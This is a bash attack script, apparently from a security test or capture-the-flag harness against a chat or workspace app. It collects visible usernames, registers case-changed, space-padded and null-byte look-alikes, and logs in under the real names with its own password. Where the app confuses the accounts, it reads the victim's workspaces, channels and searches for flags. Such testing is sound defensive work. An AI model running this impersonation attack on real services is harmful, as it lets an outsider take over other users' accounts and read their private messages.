#!/usr/bin/env bash
# Attack: register a name the app treats as an existing user.
#
# Usernames must be unique, but "unique" depends on how the app compares them.
# If registration compares the exact text and login or token lookup compares a
# cleaned-up form (lower case, trimmed), then registering "ALICE" or "alice "
# next to "alice" gives an account that the app later mixes up with the real
# one. The outsider registers such look-alikes for the usernames it can see and
# checks whose data the new token (or a login with its own password) opens.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
names=$(recon "$t" | python3 -c '
import sys, json
seen = set()
def walk(o):
    if isinstance(o, dict):
        u = o.get("username")
        if isinstance(u, str) and u not in seen: seen.add(u); print(u)
        for v in o.values(): walk(v)
    elif isinstance(o, list):
        for x in o: walk(x)
for line in sys.stdin:
    try: walk(json.loads(line))
    except Exception: pass' | grep -v '^rt[0-9]' | head -15)
chs=$(channel_ids "$t"); pw="Rt-$RANDOM-$RANDOM-pw"
tok(){ python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("token") or "")
except Exception: print("")'; }
for u in $names; do
  for v in "$(printf '%s' "$u" | tr 'a-z' 'A-Z')" "$u " " $u" "$u%00" "${u}\\u0000"; do
    body=$(python3 -c 'import json,sys;print(json.dumps({"username":sys.argv[1],"password":sys.argv[2]}))' "$v" "$pw")
    a=$(api "" POST /api/auth/register "$body" | tok)
    b=$(api "" POST /api/auth/login "{\"username\":\"$u\",\"password\":\"$pw\"}" | tok)   # real name, my password
    for x in $a $b; do
      case "$(api "$x" GET /api/auth/me)" in *"\"username\": \"$u\""*|*"\"username\":\"$u\""*)
        api "$x" GET /api/workspaces
        for c in $chs; do read_channel "$x" "$c"; done
        pages "$x" "/api/search?q=FLAG";;
      esac
    done
  done
done | flags
